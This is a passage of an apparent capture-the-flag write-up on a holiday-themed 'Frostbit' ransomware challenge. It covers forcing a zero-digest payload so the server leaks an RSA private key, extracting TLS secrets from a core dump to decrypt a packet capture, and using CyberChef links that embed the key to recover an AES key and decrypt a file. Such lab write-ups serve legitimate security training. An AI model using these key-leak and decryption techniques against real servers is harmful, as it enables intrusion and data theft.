    print(f"Double encoded: {double_encoded}")


test_frostbyte128()
```

It's important to note, the very first `0` digest value I discovered, didn't work on the server.  So it may require some trial and error, and discovering of multiple methods to generate a `0` digest which would be appropriately processed by the server.

#### Extract the Private Key! {#extract-the-private-key}

If the payload is encoded appropriately, the server should return the ransomware message, beneath which, should be the private key!

![](/content/images/2024/12/image-26.png)

Inspecting the result in a proxy would look like the following:

![](/content/images/2024/12/image-25.png)

Take the value provided in `debugData` - either via Burp, or Developer Tools - as the private key provided in the web page is improperly formatted. Base64 decode the result into a file on your system.

```text
echo -n 'MIIJKAI...truncated4brevity...LS0tLS0K' | base64 -d > privatekey.pem
❯ head privatekey.pem
-----BEGIN RSA PRIVATE KEY-----
MIIJKAIBAAKCAgEAplg5eKDvk9f+gsWWZUtpFr80ojTZabm4Rty0Lorwtq5VJd37
8GgAmwxIFoddudP+xMNz9u5lRFExqDWoK2TxKbyiGTOKV9IlpZULFyfV9//i8vq4
ew7H9Ts7duNh4geHNysfWqdrVebTRZ6AeCAeJ2cZuVP4briai0XDq2KUd/sc7kgQ
xXGgw0t/FqiDglpSF1PFxPvUzJwcJNQhIYQCxRCwHkHqVSnToZcnjJjhgVyXsTNy
5pOLBWqg5nSnXrwl8JfGkUHN/Twbb829rIMT550ZxO8KYH4q/kV3cwVcSYfEYvMJ
JoeQFCgHiuL5EuxAUbO6KZgTnRWhWQmotTQb+fCj8siljg8dIdwxB690LvZYpvv4
yPLYgqCf9PzzgrZPvlJ+XkInJ3s/+DOL0VbCgTHP0gbpO7kdjiTOBS1Jp+FtbCG+
6omvwSg/cELNnsDCs6F1x33iR7tumeQySwNPWNGt6pOHmyGfHYL2Rxhj5S5nCXqx
GCx2q2mH8l4AL5bbzVVxEEa++Fgnd9r24SSC3bvlNVT0CDfBdoKzTuO8RONB4WKN
```
{: data-commands="1,2" }

### Decrypting the Packet Capture {#decrypting-the-packet-capture}

Included in the file artifacts is a `ransomware_traffic.pcap` file.   The contents of which are encrypted.  Grep for `SECRET` within the coredump, and save the contents to a file.

```bash
strings frostbit_core_dump.13 | grep SECRET > pcap_decrypt
```
{: data-commands="1" }

[Add the client and server secrets](https://unit42.paloaltonetworks.com/wireshark-tutorial-decrypting-https-traffic/#section-7-title) to the packet capture file.  Navigate to **Edit --&gt; Preferences --&gt; Procotols --&gt; TLS**, and click **Browse** under the **(Pre)-Master-Secret Log Filename**, and navigate to the `pcap_decrypt` file saved.  Click **OK** to save the changes.  Close and reopen the packet capture to display the decrypted contents.  Click on one of the HTTP packets, and right click to select **Follow --&gt; HTTP Stream**.

One of the server responses includes and `encrypted_key` and `nonce`.

```http
POST /api/v1/bot/e542cd81-fa30-4d32-8603-7a15a7003b89/key HTTP/1.1
Host: api.frostbit.app
User-Agent: Go-http-client/1.1
Content-Length: 1070
Content-Type: application/json
Accept-Encoding: gzip

{"encryptedkey":"3514fcc07a4881b2711a41814ebe25fec0d44da871117e06dd7ddef304d9aae98d7c31b95d3de898c8759c40401ee40d292b4130adbc40bb5ed0c50ed5e9af8abb24d770cee9b7a8c2d1ac2a8c00d68d48aec25422616de8028f82fed09d10393d5fa1d285395f6f296b0a7b5935fe09d6e805e5fde547a1f47b67c5941f55859cdddf36f45e5da9f10d23cf7a1462288b9bed892ad397e89657c13113a54b4ee57603c85104947995f0ac3a1d7871ca0f2179db2d8cbd19f99a2456c801a56529edfdf6d11194183b69d07495c7763b15d9f034c09bf32420852ab0f0a35f3be2dd75b1f14d9dd38df1eb20475852c3f3b0570008529ea7d7762e08130884317f15d0d260bdf4ea955841ba91f5ff83b511c8dd0655f351979e41707caa3c86e4e411e2b1e8c74a53776317e46e4763c3dc18491cafd494906ddd5be960bdeb9a25ec871f602782f8f2c710d3053caa6cc473d49732c1b428eb47e409cc2c01417039fc9f2b077d40e7fd86e235531a5eb186ac35d1b5a206a6929f21a141d263e60f1f53b169efeab6dcc9bbf5cd0c1bb53bb22aa4caae99c4d09f024188174d9af36fbdb934a13b94a6b530eb3cb113c9f2d2bedd0a5077d7a590eb7645f0b9f844b017e9ac0466010c9a8e9e077e1221862bc049f93fae90dfed6677f92985fcba1d8de0125fd698b6361c4e577e21d1fa0589e05fe2697fa04c3f764898","nonce":"76a2564baf3709c0"}
```

<p>Take the <code>encrypted_key</code> value, which also is found within the core dump (<code>strings frostbit_coredump.13 | grep key</code>), and place it into <a href="https://gchq.github.io/CyberChef/#recipe=From_Hex('Auto')RSA_Decrypt('-----BEGIN%20RSA%20PRIVATE%20KEY-----%5CnMIIJKAIBAAKCAgEAplg5eKDvk9f%2BgsWWZUtpFr80ojTZabm4Rty0Lorwtq5VJd37%5Cn8GgAmwxIFoddudP%2BxMNz9u5lRFExqDWoK2TxKbyiGTOKV9IlpZULFyfV9//i8vq4%5Cnew7H9Ts7duNh4geHNysfWqdrVebTRZ6AeCAeJ2cZuVP4briai0XDq2KUd/sc7kgQ%5CnxXGgw0t/FqiDglpSF1PFxPvUzJwcJNQhIYQCxRCwHkHqVSnToZcnjJjhgVyXsTNy%5Cn5pOLBWqg5nSnXrwl8JfGkUHN/Twbb829rIMT550ZxO8KYH4q/kV3cwVcSYfEYvMJ%5CnJoeQFCgHiuL5EuxAUbO6KZgTnRWhWQmotTQb%2BfCj8siljg8dIdwxB690LvZYpvv4%5CnyPLYgqCf9PzzgrZPvlJ%2BXkInJ3s/%2BDOL0VbCgTHP0gbpO7kdjiTOBS1Jp%2BFtbCG%2B%5Cn6omvwSg/cELNnsDCs6F1x33iR7tumeQySwNPWNGt6pOHmyGfHYL2Rxhj5S5nCXqx%5CnGCx2q2mH8l4AL5bbzVVxEEa%2B%2BFgnd9r24SSC3bvlNVT0CDfBdoKzTuO8RONB4WKN%5CnkbqNj%2BME8JDHUA39ld/yqIViGjjAER/NTishk5zk0419AiQpHfOUnCNxq17NZP5K%5CngLxx7xrTaLdPm0X9aMOcquIPenjrwZfIVpyqZoUn/D0zinoNInok8CFdbD8CAwEA%5CnAQKCAgAAgwz7PZuaqRsuafc9YblXyEqTphiCBGuIhuhul8hnJ2nb0ONKrDx9rk1E%5CntIizkR8BIqqwonVoxtH9uLKUA0oermwLZFtTqye6CapTBoZ1bXcELlhz%2BARBnHyH%5CnDG/rLcM%2B3YSsxu0AlzN0rIGX5Lnj4jTGuFvlHntmGbLh9QqHJDzZKWmTACqUcTN0%5Cn8biM%2Bv4w5Rtq6PQot7vYVRcIBnJpTv2oqyOfRT8Frao9g213JA6xnI8CK9XJ83wx%5Cn56kGrinABUxaoKG6s33%2BXRHTursxKDxJPxzP6NJsgMtU/8kw0lAKghoLcofEfmfe%5CnoUAl7RYwOfdgUdVJFfws3vclPFxAUMNNiJW8Tl/IY6mZ5Pp1Gpi%2BomBOyYfk9iyM%5CnS8R76afj3d0RhtT0Jii88yFtMBVFLSL8Y0sXEXEMdIXtox7fcb2TlZxXodYJeHJC%5Cn0dLQ3b7CB%2BSPyDj3xZZHEFj4DRXwuCYKlXsaomXL7q9bqL8ljjJqc4WRWCe1%2B51e%5CnsFP9fUMzuc6lcbHczLhN5dgR%2BcqriMo8LzrwpNia6DjGyBMfOyPLiN0Z7ZfXrXDv%5CnVSbBjrMqeMtC6SU10Cd2mVZLNJLjGnIwf/Sduo7VoNTg8F9GcaUrSqHKuB3dMU9c%5CnrvRHBxsDr4iszW4X0LCM6zSU84aES1kP/CNKg4zZXV2GvYMGFQKCAQEA5wFd%2BYbE%5Cnn02HTZo%2B8V0R/cK38NvEDAASKxEsREOTGybKw4B9oCL64sE8RYXOrbYo2MGLC7JL%5Cnq08yLrEWCcWCObdDhMbTxYV%2BJ0rSGxiGjiOLGGoWwgKHS1FnrOBdL7bFBqayESji%5CnEqfVNk2VrmlhJKOMWwb2APGL8s4qdQkrHWwptpc%2BUDJuJHdc6QCsHrHyafahfqwd%5CnaTHpyBRqIK69FmMSBPiSMLxE%2B1GI2yoy00Z55BEEJjQ1bTG1HdOkrNf5fBf%2B6WNA%5CnA3dc/2LaDk7Iotl5ZguhlwUQxZzxWhn2X23NVcQJGjJ4s0LwJyzPdi1CUlgA/UyQ%5Cnr2UaD0nxYXl5ywKCAQEAuFfQ2pMd0M7C%2BR7SmfN3765oqGKL%2B2FwkSgrhUW2aWzl%5Cn27SmyVSC0LloGDG6GorrhtLiqmfFGDW%2BRBpG0aJITGOSbe3N0VH9pSu9buurnvJW%5CnDjijaNDKJnuihnuBH1VDsHCZROI6WvDFW1xyBPXo5nRVY6y5Or2eGTi/kbB/rEld%5CnEdvuA2CcwYOSnuffccQ8TRI%2BRXLV1JDT3lWGKxRvyGuMUINzNk0nZN8X/Vw1SI4J%5CndfZgWroizIZ9cu9RhYPdzqKW55TduKRRFDbSbQEecP8/HxUw0Zr3S3Z/dWA2vSmK%5Cno3OxmSIxnNlAkVZwrtoLr8qXggvN5dUdw/0BTrTY3QKCAQEAxDcqDpBFpRaibe0t%5Cnt7CZXpWtzh2tyY%2Bp3wEIO7e2VWK%2B6g7TJllwB3mha2A77NuEmJDVPYslsQ5lDroG%5CngShN9B5RcI%2B%2BQ9GfFVr9WlybtlJEjOlYCVVCfFxaFsLBBI1Xj826BM9YMAZ1GVoP%5CnYQVLqWZuCse/349Mk2JBOAYgpC5CxEB1goNDgSAOQC/9A1mdEhqWlFU36immbPfC%5CnKZ6jKEfgf25wJotUgLCB8b9HSqRbVriJcLX6B5UoRXyHLPWKibiMIsvWDNuvl5Hs%5CnrCiJTaIx9ta8W93GoEQt0Z2p4ucOeeI45RKn6YRbHrt2QOgypGTx%2BjW10/WpjAD/%5Cn0g7vvwKCAQB1VV/YX9%2BQcqpjSp0d5HwokMiItQEIZkLyAbGByJeMjwXXTCsE5sfE%5Cn9t4s2CnujxHO5RflAtvOxxZt3pPJBxQhmxcu5TglzZw2r5qJqXO5XeIsdxx7sLma%5CnuQL/uki7mtfUzDaiQ6SFEc9skXD5e1RcqxtWsC/OFbc1sossvjzlemTE40mh2LKt%5Cn8YM3pbrxfMgs/jmolqlH/U79q04UyZNE7D%2BJV8HThFRYvi9U0oYPwmh/Luyxktxn%5CndgsPRwiKhR5/UbnfeT%2BPMPdyeFqDizzHC5AvxpsmLw7Md4Y1PaJZ0MEvvIoEQGF3%5Cnxkh0uaJLiPn7UGYTHlRVv8qMXtOgNzf5AoIBADMC2X5FBjyxv/yTAROg8Dn90Kth%5Cnp2PqLDVGeHDL2v0xcyvIthIve3/xGZgtBghfSyMPcqZ5s8h15m%2B/QNNd95zl7xqF%5Cn5DJPoP66w%2B/wM%2BW4m/voMQM1kbQSnDqttLzG4TAXrjqklvx0QQAJAkC5X9L39WuE%5Cn%2BuHrkL2DOOn32tcSzic8SHMcZCg6VS/VIXi9C70Xq4pwa5RuFAtV9vBo90vD2m%2BF%5CnyIHlLUXkLRxFZPPQZNwsACD8YoRPW/w60n2z7BzA5PcIZKNJlZqa9ixBunIxZXII%5Cnjd6fDxOeVjU6usKzSeosoQCkEFvhlkVH6EK6Xfh6XDFatAnZyDNVP/PPihI%3D%5Cn-----END%20RSA%20PRIVATE%20KEY-----','','RSAES-PKCS1-V1_5','SHA-512')&amp;input=MTBhZjA5ZTI3OTNlNDExZmYxNzI2MzQ0OGZmMTlkZmExMzMxMmUyYzRiOTQwZGU0ZDFkY2I3YTg2Y2E0YjVhMTVlNGU3ZDgyZGJiZWY3ZTJhYzQyYmIxOTZhNDFhZjdhMTczZWNiMTk5NGNjMzY1NTYwZDhiMWQ1ZGE0NThjNjc5ZjZmOWE4ZGZlNjJmN2EwNzg4Y2JmYjAwNzIzZTgzYzE0MGRjMTdkOGE5YzA4ZGUzY2UxNDZlMmU3ZDdjYjkyNmRkODRiNmU1ZTYwMWQ5OTA4ZDhhYzM3YWFmZmQ2YWEyMmI1NmU1ZjgzZDFjYTFkN2ExZTdkNWM1NDhhMGI0MGQ4ODVkYmVlMmI2N2I0MmZhMTJmM2E3YmRlNjllZmQ4ZjAwYmE1N2UzYjA3ODY3NWY5ODYzYjEwOTE0NTgwZjEwNDExNzJjMmFmMmFhZGM5MjI5MWJlZGE3NDc5YjM2NDlhZmJlOWNjZmI1ZTc5ZmIxZDJiZTg4OTBkMTc2ODc3ZTFjOTRlYTdmYzMwOWQzODY2Mjg0NGVlN2MyZmY3MzA2ODY1MDdkYjdlYWQxMTEyZjljNWJiZWFiMTUwMDFhNzAyNzlmN2Y0Yjg0N2YwN2M3NzQxYTM1YjkxMjE3ZjVjNTViOGQ0YWEwYTMyM2FlNWNhNjNjYzVlNzkwMDc5MTI4ZGUyZTJmODQ2YjZhZGM2ODQwNDY2YjhlZDVhZDIxNzA5YTYyOWY5ZGMxNmUwNDg5OGU4ZDhhODVhZDY5NjcxMWE2MjAyZGNmY2QwNDgwNjU1NThiM2M0NGQ1MTdlOGQzYzMzNzM3OTg5OWIwY2ZmMTkxZTFmZTE2OTc0OWYyMDRmNzgyOWM2NmQwMzllYmJiMWRjYzhkMzY2OGM1MWE4ZTBjOWI0NDZiOGQ1ZTMzY2Q5Njk2MzZjMmRiNTAwYWIxNjk3NWFlOWQ0MzE0NGQwODkzMWEwYjZlMWQxZTY4MWFjYjQ5NjAyZDBkZjFhY2VkNmE1NDA4M2ZmNDA1YTUyYTQ2MWJkZWM0MDhlN2IzMjA4ZjgzZTBiYzQ4YWE0YWFkYmI3OWI2YTk1YTkxZWIzMTAxMWIyY2IxNWRlYjQ2MmUwMzg3MTE0ODRiNmU5YTMwNzM5ZGM1MjRjNjVlODRjZmIzODk1YTgzMDA5ZDg2MWQ2NmM3NzZjN2FkOTUwNDVlNmU2MzQ4YTYzNjEzNGM2NGM5ZGQ3YTFiYzJmNmI5MDQ0NDA3OWE3YjFkY2JiMWI5N2VkMjM4OWIzOGRmOTJlYzI3OWJkZWNhOTE2ZjM2MzcxYWQ4Y2Y0NGU3ZjJlYmYxYjlmMzRiMzM2MGNiYzFmOTZiODAxMTdiOWE3NWNlZg&amp;oeol=VT">CyberChef</a>, to decrypt, using the <code>privatekey.pem</code> private key.  Be sure to specify a encryption scheme of <code>RSAES-PKCS1-V1 5</code>.  Paste the <code>private_key.pem</code> in as the <strong>RSA Private Key (PEM)</strong> value.  The output is: <code>9e5c6556e8aa963063c33e7af1c9650e,510f1ccb54b9cbc7</code>, which look like <code>key</code> and <code>IV</code> values, respectively.</p>

### Decrypting the Naughty Nice List {#decrypting-the-naughty-nice-list}

Using <a href="https://gchq.github.io/CyberChef/#recipe=AES_Decrypt(%7B'option':'UTF8','string':'9e5c6556e8aa963063c33e7af1c9650e'%7D,%7B'option':'UTF8','string':'510f1ccb54b9cbc7'%7D,'CBC/NoPadding','Raw','Raw',%7B'option':'Hex','string':''%7D,%7B'option':'Hex','string':''%7D)&amp;input=QmojbPY6obI59JSZbvBUwVhjjxJR1U6F7c485MIgW4Cz3CU3zxa91JIz1F965BEyVh5M90zSblbWib3zIcYv/i1v52vZUct3t8YydMMkG6PSEDG5V1H%2BKMByLid9Tfzj5skF65swqK7b0SlMwdni1x9fFa7FBzyg/8xR6XWyS/FgcurbdfA8HYzeQSodkXi92V3yKvwOKihPFAbx%2BdkUX2RtnzYCyt1agTOdq4SE8OkUpqrfGorS8QJLtLpjqedbQTb8bqnvIdeQbApsRMV6l4NpPCxPG1YSvanS9zZqhZJNRHfOGDk9q0w/Hc9L5ylC4RfVv3eLXn7gVkN/odBdj1hIdtukdWX4BOP4Dd4xmBCkQ1MJc2ZiIBaDMmwrcdbM%2BsJgOnwUx5ty1IkUF8m9/GPcvfnmiJMNPBbZXpm5GzxoFgX6gsnz0GPNXSALafn71htzzfRLsm3SaaQgIF5KDcuH3Mr5/Vs%2Bf0lqfWDCjNRf7qXM29fir24Qx3aZzoVfssMvyg3k93gKUqXlcQ1y2rTRaryzf1ynbznC3Aez%2BLht3RcioUTxfMHxnDWb6GMAzf%2BYsoT3hwnJ2o/n8CIRlAhCcBpfMV1iGixG5BvHNB5S/UCc/F0RlqzsIaG7e/bYRmmH3PQGGkGz8rR0XLt%2BCvegVpdCnADUxomhp9vi9GfcmytNp6ggRFxZoOGgxMgDHbRP4buWoqNLQMyKWj5Yk%2B43Cfod50KQ0CPptsI72J5MOrxHbtYDHpHlnlNDUNM6skX3wTtwVUZfe3T3OdeSGKmzIBkStAoNn%2BA5fXweCAnpsR/BVjSI2MouXSShzF68tpl9tXKAGLYcfwaS81WKsqjEaUfSmS8nndh7/KoE8v8xnWd3BeEnCc74nXUG7O9z75qLlG070njDxKSgA416UeessOnumbOjVI1EInGPzxf6M6mFowBOFcvUvc3FEuZ0144hhGan66SQrAODGKBZjxhLnvJRBs1VBLddU9Imp74R8NuAmmIm5hpsIXciqoLRIUuOpfGmGRyRuIprzXZzB8GK3dqakqmhGFwrQVyOrINK3CBW%2Bg1G/oE2dKvv487rAI3toXCb5E0jeD6Hy608r75gZmoUF47dpz0BMb7MOjZIDIg963lsKH/z3/o7Ajvof6icLR39GBL6NYmJF51ooGPZ3LdeByfAgcRgHR8GePSw6Xrv9IYAhwNiOrdz%2BrEPLT/PKWCOFMhuI7bYgaEvusTBLLFbBDDmzyIyN97dM39ukgBgegnBwb8wawQZzDBstLnTRTcfuMSBZeWydoFApB30UsNchoKu6O%2B8SpxalPujAqT3tqqOnT9P%2BIsyY5WmqFQF61acPurHw8OENqTid2Q7aQQ52itwBF7Q2GUx8v1/F8P9G5PCiEHvFIirmgvGjl027yNHeZOnVibWsRnZnsE0BRCRMOX8ycmdHyRIQRKsn6t9Qcf7HJayZLpmHMcy/YHZILsQootRnTVlhHIXWewRKSSAtqC0Eqp2Us5ugTWga2nX1RUZtlsDhEGYQchQD4f0JZzL2LOx0v9QufTKPyLRM8HhAChj/FgtCOIWHe99cuoWhnbl6rRgL4kGuVGmv9vTPC2Z8mFOU3PsMUdugQBuioJIX9gHFypLmNBIEbFgAM5bwBHdYzcXjfI%2BP70HlDhr5ovPkJxv7L8v1qcRiI41S6jcAK2vGXO2ErCtriZppiP/nPTkesbn/dVSS2/B%2BegROHJVxzuz4EJW4L/19i9CPg5tfWEI7RtLjXPG%2BwKgcQmU475cHvf7Yt0hedJOjNp7/EjDFSnDHuaAad4he1tyupjgGotrWhTZkDE5tjRUyGZkj92OuOnIdpfRXaIhd8sBLVMo7tfnVmqT0egjbp6svn94swg8U9nmDr%2B00b2Y7Oz0lkhNyAu/7K8vJTZRnidAwt0qJ/FYHA84H/2nyb7k/cIuH8f5O4Q8KM4YIAU2rIJE0%2BWiAmfmWAwcsOg07HtCna2wKdthlTtT4oNuYdXvXNaXAkh97zy4cpvbm8s1voN%2BT5KTtp4vQGDhTa80FQ/ZYeCCRMAUhFL%2BlhbQrT3PvVsX3rHko9Ni9wdzAjDfkhBCBD5WEGwLM6u%2BTR793QBtBHKX7TWaVba/hzii4WBeU57AelUW6Y3pR1hf8hQPbNcNJHFDkXgW2QzUNZO6A93Cy7GPJZicoHxgy923Gwbc27Dhg0At4YkLa5E4uTpobu3zTxalOI6x5P6OQSfBktMjZBg1xG6BlIhpAFCtdkIJWf9l/itPNJSE/uT0Fen76yPlfX0J1aIFBX0UfIAt7V4yPI2UglqOTpF5YDYty0ordjbTmNRNQI29waHLlJdEI36YoqDwuIYHyapSTmz6KJSC8UefbI%2BnBjjJlUVa69olECo0OFJ1S98zJb51aDMyb4hEgg0VR9F8tlJ0V10vrFh5GXv2vu6BiQkLl4q7bfOFKSJn8ZXMDH7wMcV6pXPKCdPk0fPT8ndwvRfqkNVqdsWji/cvqvQFqbE3QSNQkPOI2BefYtbUUKgLqwhGM2ULqynU2IozzQVoCIhLOilBTwzsAn3/fbnAkBsDeWUAEM7jdkLRI0cIyxwAMNbYY0EDjSjdOf/5pE2bdsV1qvYlC6ZksgIpayowo3hZFB4pmk75%2BBDsc3xGovkRBz/H%2Bkn%2B%2BYD4ASvvzyMKBKr9BAs5yIvIbSGr9g3nfWDegvJooT1q6VWMYxkqAv0dBY/wvK3QrXKQ8EYru1OJzpQVyQ0h9g5CGVzL/IVobh2WJrDzD2Fj6CKwT1zyU%2B30Qz1fDBIVoQuKMgmYzWtHATaLZ/3B4fvJTXPjcWHmrP87N12frBWmsSJKMCgB1lcyGgisHdG1m5Zv6Ux/hYzxATqB1xiC8owpEvXnx17OLFd%2B%2BRkqvIRQuOeN2DJw4efcqxIHkTW1J7ryYjyLpPHp0eSlq7IMxK0CdUls72uMCYF9NOI/gLPvRJoKLInDy0K7TL7NOtsbK6n1xROuZSmlRe2q3F1QLujwr06pg/PzCnxACrr0P5ixt0C5c%2BHrSAQeoEonmZZZJLjztP52xKZcMmoo/tqJDXKNdxqInU6/FYEJ3%2BTF906drUSfOEoVGVkFm2eC5OtHfV4B/jQW9EwQtfTwK5tAmQgXRJmj0Z2JB6dBvhN6Vy8r1bUUc1pyxDdEzmBhmjMpQvHGPp7SD3/vVykJTin/G/GOdwYptEcd8Ql6EkZtdtfVl3Qm5BruuzEOtydG9EvLPc7K2BaVqStxsv0PviHkaqGD9W2mSjnCOwxTzyc6WKUGWu4IE2TFvhcuA8Q0zEZVenxOy6xk9N73XZymAjXfq%2B4RGxPERrjYdvpARbHFZz8YtaAMJ4DciFO0LwUOO5RIvtyQtNMBcDf7/0aNBf59U76h%2B8DkCbadsf/9IgunVHEtrprLKiMPdaWYEdaBQgVVNnGrS1RG8OSmQn%2BHVLWYsutVmIKLYhomGz1LxjR5T%2BsuF82uR6r0l1mCBVoSg17AsFqJ59GWqfOYPrqLOS30AXR%2BEr5XC9DbKr%2BzWXX7odii9n45WO4oAtJDM/7boiyO3YQFkRbtl2ZShYD7Nu/lcIRTZZTk4sFu2uJQ/2VRduiKN%2BHJ6MqoMZWuW22%2BYo6byBfgsbaTFmUZj6hsDW8HhyrINMtY8Fi8OGHNnz1lnhPIz/qUtzQ3p3bC%2B66dxUKa8dbeEAAZm3PlDTWtZ/QNo2Sx5roIAUcqW/rKamnHdfdwHSwGKk3ksH2xsiv6MzS7HXidxhqeunlMapRSnWYIwifCGHegBlsMe%2BG1XvGizmeDrWuYv0uE9l5lCLvtCCmBl1gPq9PyaeuI2yhGm9gweDz9R65H7DealUD4dPhO0BMGxSNpV1dItmOA7P8FHvwYsP4wrW18cLOK/dhRqd/5ruqvRUqSJGw%2BKn2Fs%2Bljh6cVNDgSnh4NnKjVi6ApfA1xrl7tQaZbVZPoe9goRdmbU6LmkhGukEDMv5pwR/H/XVdkkzsa7RRp5LmDsYF9cL9gBNt8ZTuTSifwONS35JQeQPG/liZ0IJhvyd1hvp76%2Bc00JPsui5CaAMCCxgOKhlwzxEiLzYfOhJtL5h5AJOpqk83OF5ndjo9TxjENTJV/aSBRBWeuM5bCtDXYRLqEJXZxhFyqCSQMFIWqRbp73EQfVPPmskxl4OqiByS7BpDVp7sRSomutEXn3uTRmvK/jB35GUKJLvJJeKZMgsnPZfLcfOVoLdN/qXqog3/eJUv3l2wEv2mftZlQd3ZFqnJB0bO9CJB2rkaZVjuujFYYATOIXNJSej4Wxds4SO%2B8rHb/oLGJmxsxqnh7aFMIE9pwoNIYVwn15cWWCxJjlZucTcpf0YhJwNh/e%2B/8R%2B2On6rguuiyGO5ym1SFttDyvEtVr3lQkAAjFPAPNnD82TiGVVSKZl%2BS0Xm7qojswx6RxpipxnmvZx1Cw0QVfzOeoTtx9zYJUclcvedP8098u707Yd2fLzNrXIo%2BPrtZH0hM5WDzRTirsgsdoml0TAc3Z0Nlqdl90OzZgD9AS0baJpN7TvwdMX9cdO/zsvZXV6wW9y5kypdfgy3sHCuyIENYZF1jnWGXuMoMxZhmyrWdouem6Ch6QO5mPhkUMTlNG/6aHWZKKf%2BFkn%2BPDS1r8Mm2yk0v8jVOrKPLvmfAn%2BRyHncT/vqr2PTGlQd09qIk2DZMbJXtay0nkEYYyVxUtsNJ7tF5HfPzP5kvcy6agqUJH7VhRqPlccexbNIX9oJylvdV4ebMqJgZ1MhYujzyTlPnnaLpoET6CY7eX/yiNL%2BJ9N2MNCAJOOpLz5K3H4rm4tBvR/fRFfWpUFqU0D10JmH45unNCsv7ODZHQ3LzvrsOIFF0ptbXY86J2wOr4xBCMBQAUJhSJlBlMnOpoCscSBh0Jq3oBi9fKh5lD84my6PH%2BSEE6hbZ176sVwCB5Rb1wGMrpFWATLRdEXNxB2ESO8ZPi2l6r/prCZWtLrzAwQrMX1ohv8JqmUm1o5L81U7MKVvMk7pZfAqr9Be/2WlbJdYtw%2BW%2BbPxSz33tsZ8VYmVyYmrn9lnN3ek1aT4XvZ/ZWh4kK7IbpPjpJdhDgVelwMosihldSjUmhR90/QkMdc562pm4flO78gPgEoLM0WfslxuprhmhdYZO/pr9u7h001oq6x8WXvVpdWjWZawgca0OX9XuZbe8NIxI4rC3oqIg614BXvvkMEovjQrA3KON4aEBqbVTVd1%2BnevTWlcUOmuuMxmbSIjI%2BN59iIHTh4DgGTHzFZTa6w3mVPirtWXF2FmwEeNVW/U6NeVlaYm0QISx6DT23NeBeD/wMUwL90VJ7TSdwFhUBLZTYFtJ6P4sOYf/zS3LG/N0LRJnI8Gjbvs/ZPL7PHS5jfdO0ONwzW1r6c3cBqXSrmhgwYqxQ5jSu9Sr7reZ%2B5D8Xc2hLHeraEarj8afaRUNESjZHuRYpAr8g%2BbIMDI1BVin0d7GAREPE/%2BdxJGaIX9eUN/esDTW68u3EKlcOEZCiEjk9W0e0/Ks3jwMGl5ws8OuaZX/m/NBpI06os0xVG9QQkoHBTJ9r3lDijjziw5Qi8WqzZJ2CCIczsC2SCsJ502OqwuGKFqlfRFk%2BxV4n78nW1Z6LG%2B06oX7BTPUgZM3zxu8RxbEVwZuxkS%2BoFwjIa2VokWHjEdbcBt1IzDrNy7ZDS5Y5eAsuJUzKxNPgOveZ%2B2qIU6dXrUu%2BRT28tucYxc8/gSofEkMhIn1D6pZOOOhAAwk38T2h29zrBxB5RuJWlp1aIiCiHrYWY7RviHVgCwIfzVHI9WI6TGXV8ih5RN7Nph19948JRbFw%2BEKJVQgkHWUDFSZQSCHgkdwp/J6cqmu/aS89igECfGudMYABSR%2B2MRGyDsgPjGQjR2DFYk/zJ0v2kQUJxflZv3NnNFt19eS0O/ZZlMaHXmeA2TEYxso5fmGDG9nGmxMHrxvMyKoTuFJTBuZtLTInT13Y/7YwQlZvuDZIB4NtfDFL0AW3ekSzqWNnmaxcA42l3iM%2BBfbo9Xfhfkljmea/g8QgCohgitVgy/UKLnvBKIN4Bc85LBSbbYT9ba01zR1VZl6JhaOTZbMRbHCuANvdw4K34Rs7KizAqoVNfCr7QHmCkC2hk4PKyaZRE0/Y/vC70RhW8f/5m1IS/c8FfKpJuNt/43gQ1zRbQSl%2B44LvRty3skX4gg1DvHrmP7uvsXl3MKE7JLjOExCmb8f2Z4jp6zWf%2BrnnpyFJ5MMn74G8kuwDBCmrAs5fuCnjcmXT%2Bk4OCnANZXudSustCfECArU/7/CfAXIlxebwb0FCU3mNYxcUaJGIUy1GZgcGU7C4gJeU87Kk9tU2aAIll0dNMOlMv2W0oe%2BUNOv2OT6YRMIrikZ0LlD0ZvDHtcUdDZDC%2BUkdUsoV%2BCxdcUR4%2BZ8jDu/mLXiz85MNMXPV9xyIbcKNhEc4rAfY%2B5KWjnVPAsFA8eawC8BWBPdyweZ6i//28WigltQE07NU%2B70eULGan07lZ2U0ekMeD3e2oqZZKI1%2BUtfjvIrQZFJ3cTxr/apGKxNMyg3fFqkzshwvuQNdynYVKW0uD956dkHljwKIxiiSyV%2B9wrY4FWzpPAQRpqArh1sEat9sBqaKFLaHiLkzpkCyDBgOHYhj7Gay4peFwqgEgk8xPKA1hqkPzh0Tb7l9Sc1JWsG1iEiBnPA2Qb92PlVoJuMAg2xWPje0famlVPkwLwM9qSBUn2HI/YHRO9QGI8Mu2V67iC/jt%2BL2SS25y4cC%2BTGsaNxDYcU%2BGUdeJMSoMyqTm0D/h7VciByUS45XXhWJA7WL7MhQD5Zk1q7vbuPlK4tNSwU1oP1wOLQNFkfD%2BPF9OOLNSTH8w41osuj3KUepjrydBerbo3y4z3GCheLheQUw6uZdwZTyxdb2VyhrL66RssjihJjT1UywJk5RgJDwMi/XFh4IpCa6GiVdYBRTFTd5ZMrI4FR/rg3zCRUWCNOmQ1tvr4nrQZWIirQ7trM3o8ybxFGx/Cp/A72SXi6AGgQeFn3QYSHrMWK9ZF%2Bmp5PN3COMpAUOuXBec2Dy3VVo5vh8D1pgdM7avYCE8fr6p%2B65YjrMKG4OOZ%2BSgMQ8YR0LAAUpiv74/RrOwHurSPYImHmn0x4CnVf6n1mIUndI4A7pnzZM/3vPzpVy4eWTehkpo8pM3USRyBLAWIELRP3CZeO1QfOemJ8W/PMiOmFcNKq3f5%2ByU1HpXWVGtmKCR1i5IaEJ3tNEdEwQwByKGjwgSAwBerl%2BWtsFM7x0WIIyW7fiEO9qr4uFnZtT2LIB10RfxA9tlBn1LuCEMgbi4cS1X0s80TXwbsi6AbYgVr298EqBbtj00vBijEVhHs2VzHRZ0%2BWeYMtns%2BgxYBHEAp0ct8CW1ul%2Bq7nxJ7Owp5k3jxCKhoVkLGZ5i8dYt%2BIngUfnXSXyxcyGhdOqkAJ8X%2B5R12n17dctPWwKrzr6zB18fyvnxeMGtEyFeQIXXg9ptn13%2Bgb2vq72FGMZP8dFappIMM85z/dAJ6uYikNTX8gsthaClyiCAvkHXbfQpu69KP%2BdDI6em2T9fnXvdk4bucpO%2BoClxNQNgTEHPzGB2DMPhmVl2BmiZtKlCaoan4xvcZijKGJzS5E6Zdjl2rQ4pgDPPfo38kEKn/7Y48V3Fj2/IBtADVQcKHGnLZ1xUHLVyjRY/Jb0SiPdFQnOZPZsMwvSjau/F2nCZ7YUA4rpvJp2PRKLS/DnwajxY4F9CVs6w1bOK7v2EgY6LO3oO781ps5/VrZYY